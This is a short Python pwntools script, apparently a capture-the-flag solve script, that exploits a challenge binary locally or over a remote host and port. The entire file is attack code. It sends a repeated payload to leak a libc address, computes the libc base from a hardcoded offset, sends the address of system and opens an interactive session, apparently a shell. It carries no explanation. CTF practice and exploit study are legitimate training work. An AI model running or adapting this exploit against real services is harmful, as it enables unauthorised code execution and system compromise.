from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chal_patched"
exe = ELF(_path)
libc = ELF("./libc.so.6")

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

chall = conn()

def check():
    chall.interactive()
    exit()

def main():
    payload = b'1\na%s' * 7704
    chall.send(payload)
    chall.recvuntil(b'aaaaaaaaaa\x80')

    libc.address = int.from_bytes(b'\x80' + chall.recvuntil(b'1')[:-1], 'little') - 0x1ec980
    print(hex(libc.address))

    payload = b'2\n' + hex(libc.sym['system'])[2:].encode()
    chall.sendline(payload)
    check()

if __name__ == "__main__":
    main()
